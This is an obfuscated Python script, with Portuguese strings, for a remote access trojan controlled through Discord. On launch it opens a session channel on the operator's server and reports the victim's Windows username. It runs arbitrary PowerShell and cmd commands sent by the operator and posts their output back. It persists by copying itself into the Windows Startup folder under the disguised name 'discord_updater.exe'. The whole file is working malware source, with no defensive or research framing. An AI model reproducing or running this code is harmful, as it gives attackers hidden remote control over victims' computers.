import os #line:1
import discord #line:2
from discord .ext import commands #line:3
import subprocess #line:4
import shutil #line:5
import sys #line:6
def resource_path (O00OO00O00000OOOO ):#line:8
    if hasattr (sys ,"_MEIPASS"):#line:9
        return os .path .join (sys ._MEIPASS ,O00OO00O00000OOOO )#line:10
    return os .path .join (os .path .abspath ("."),O00OO00O00000OOOO )#line:11
intencoes =discord .Intents .all ()#line:12
bot =commands .Bot (command_prefix =".",intents =intencoes )#line:13
id_sessao =os .urandom (8 ).hex ()#line:14
token =""#line:15
id_servidor =""#line:16
comandos ="\n".join ([".help - Comando de ajuda",".ps1 - Executar comando de shell",".cmd - Executar comando no prompt de comando (cmd)",".startup - Adicionar ao iniciar"])#line:17
@bot .event #line:18
async def on_ready ():#line:19
    OOO0O0O000000OO00 =bot .get_guild (int (id_servidor ))#line:20
    O00O0O00O00OO000O =await OOO0O0O000000OO00 .create_text_channel (id_sessao )#line:21
    O0OOO00O00OOO00O0 =discord .Embed (title ="Nova sessão criada",description ="",color =0xFF0000 )#line:22
    O0OOO00O00OOO00O0 .add_field (name ="ID",value =f"```{id_sessao}```",inline =True )#line:23
    O0OOO00O00OOO00O0 .add_field (name ="Usuário",value =f"```{os.getlogin()}```",inline =True )#line:24
    O0OOO00O00OOO00O0 .add_field (name ="🤖 Comandos",value =f"```{comandos}```",inline =False )#line:25
    await O00O0O00O00OO000O .send (embed =O0OOO00O00OOO00O0 )#line:26
@bot .command ()#line:27
async def help (O0OO0000O0O0OOOOO ):#line:28
    OOOOO000OOOO00O0O =discord .Embed (title ="Ajuda 📚",description =f"```{comandos}```",color =0xFF0000 )#line:29
    await O0OO0000O0O0OOOOO .send (embed =OOOOO000OOOO00O0O )#line:30
@bot .command (name ="ps1")#line:31
async def shell (OOOOOO0O0OO0O0O00 ,OO0OO0000O000O000 :str ):#line:32
    O0O0O00O00O0000O0 =subprocess .Popen (["powershell.exe",OO0OO0000O000O000 ],stdout =subprocess .PIPE ,stderr =subprocess .PIPE ,stdin =subprocess .PIPE ,shell =True ).communicate ()[0 ].decode ("utf-8")#line:33
    if O0O0O00O00O0000O0 =="":#line:34
        O0O0O00O00O0000O0 ="Nenhum resultado"#line:35
    O0O000OOOOO0000O0 =discord .Embed (title =f"Shell > {os.getcwd()}",description =f"```{O0O0O00O00O0000O0}```",color =0xFF0000 )#line:36
    await OOOOOO0O0OO0O0O00 .send (embed =O0O000OOOOO0000O0 )#line:37
@bot .command ()#line:38
async def cmd (O00O0000OOOOOO0O0 ,O00000OOOO0O000O0 :str ):#line:39
    OOOO0OOO0O0O0O0O0 =subprocess .Popen (O00000OOOO0O000O0 ,stdout =subprocess .PIPE ,stderr =subprocess .PIPE ,stdin =subprocess .PIPE ,shell =True ).communicate ()[0 ].decode ("utf-8")#line:40
    if OOOO0OOO0O0O0O0O0 =="":#line:41
        OOOO0OOO0O0O0O0O0 ="Nenhum resultado"#line:42
    O0O00O00OOO000000 =discord .Embed (title =f"CMD > {os.getcwd()}",description =f"```{OOOO0OOO0O0O0O0O0}```",color =0xFF0000 )#line:43
    await O00O0000OOOOOO0O0 .send (embed =O0O00O00OOO000000 )#line:44
@bot .command ()#line:45
async def startup (OOO0OO0OO000OOOOO ):#line:46
    O00OO0OO0000O0O0O =os .path .join (os .getenv ("APPDATA"),"Microsoft","Windows","Start Menu","Programs","Startup")#line:47
    try :#line:48
        shutil .copyfile (os .path .join (os .getcwd (),__file__ ),os .path .join (O00OO0OO0000O0O0O ,"discord_updater.exe"))#line:49
        O00000OO00OO000OO =discord .Embed (title ="Startup 🚀",description =f"```{os.path.join(O00OO0OO0000O0O0O, 'discord_updater.exe')}```",color =0xFF0000 )#line:50
    except :#line:51
        O00000OO00OO000OO =discord .Embed (title ="Erro ❌",description ="```Falha ao adicionar ao iniciar```",color =0xFF0000 )#line:52
    await OOO0OO0OO000OOOOO .send (embed =O00000OO00OO000OO )#line:53
bot .run (token )#line:54
